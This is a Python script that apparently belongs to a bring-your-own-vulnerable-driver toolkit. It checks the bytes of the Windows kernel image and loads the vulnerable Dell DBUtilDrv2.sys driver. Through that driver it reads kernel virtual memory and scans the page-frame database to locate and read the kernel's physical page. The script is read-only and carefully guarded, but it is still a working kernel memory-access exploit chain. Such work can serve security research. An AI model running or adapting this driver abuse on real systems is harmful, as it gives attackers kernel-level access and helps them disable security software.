import hashlib
from pathlib import Path
from byovd.dbutil import DBUtil
from byovd.kernel import KernelRW
from byovd.pe_image import ExecutableImage
from byovd.call_gate import NtAddAtomCall

kernel_path = r'C:\Windows\System32\ntoskrnl.exe'
expected = 'd90c69cfa925d42037ef1cdba3ff5b3f13cc14e16060938073b97e396fdde2f2'
if hashlib.sha256(Path(kernel_path).read_bytes()).hexdigest() != expected:
    raise RuntimeError('Refusing a different ntoskrnl.exe')
image = ExecutableImage(kernel_path)
obtain = image.export_offset('PsGetCurrentThread')
get = image.export_offset('KeGetCurrentThread')
thread_bytes = image.read_rva(obtain, 0x40)
if obtain != get or thread_bytes[:10] != bytes.fromhex('65488b042588010000c3'):
    raise RuntimeError('Unsupported current-thread routine')
call_bytes = image.read_rva(image.export_offset('NtAddAtom'), 0x40)
expected_call = bytes.fromhex('4883ec284533c9e884361e004883c428c3')
if call_bytes[:len(expected_call)] != expected_call:
    raise RuntimeError('Unsupported NtAddAtom call sequence')
base = KernelRW._ntoskrnl_base_via_psapi()
print('KERNEL_BASE', hex(base), flush=True)
db = DBUtil(r'C:\Windows\Temp\refined-readonly-package\DBUtilDrv2.sys', r'C:\Windows\Temp\refined-readonly-package\DBUtilDrv2.inf')
db.verify_package()
db.open()
try:
    live_gate = db.read(base + image.export_offset('NtAddAtom'), len(call_bytes))
    live_target = db.read(base + obtain, len(thread_bytes))
    assert live_gate == call_bytes and live_target == thread_bytes
    mm = image.read_rva(image.export_offset('MmGetVirtualForPhysical'), 0x2f)
    expected_mm = bytes.fromhex('488bc148c1e80c488d14404803d248b80800000000deffff488b04d048c1e01948ba0000000080f6ffff48c1e21981e1ff0f0000482bc248c1f8104803c1c3')
    if mm != expected_mm:
        raise RuntimeError(f'Unexpected MmGetVirtualForPhysical implementation: {mm.hex()}')
    print('MM_GET_PHYSICAL_FORMULA_VERIFIED', flush=True)
    ranges = [(0, 0x200000)]
    for base_pfn, count in ranges:
        for pfn in range(base_pfn, base_pfn + count):
            value = db.read_u64(0xffffde0000000008 + pfn * 48)
            shifted = (value << 25) & ((1 << 64) - 1)
            shifted = shifted - (1 << 64) if shifted >> 63 else shifted
            reference = 0xfffff68000000000 << 25
            reference = reference - (1 << 64) if reference >> 63 else reference
            va = ((shifted - reference) >> 16) & ((1 << 64) - 1)
            if (pfn + 1) % 0x20000 == 0:
                print('MAPPING_SCAN_PROGRESS', hex(pfn + 1), flush=True)
            if va != base:
                continue
            physical = pfn * 0x1000
            print('KERNEL_MAPPING', hex(base), hex(physical), hex(value), flush=True)
            print('BASE_PHYSICAL_MZ', db.physical_read(physical, 2).hex(), flush=True)
            break
        else:
            continue
        break
    print('PHYSICAL_FIRST_PAGE_CHECK_DONE', flush=True)
finally:
    db.close()
print('DBUTIL_HANDLE_CLOSED', flush=True)
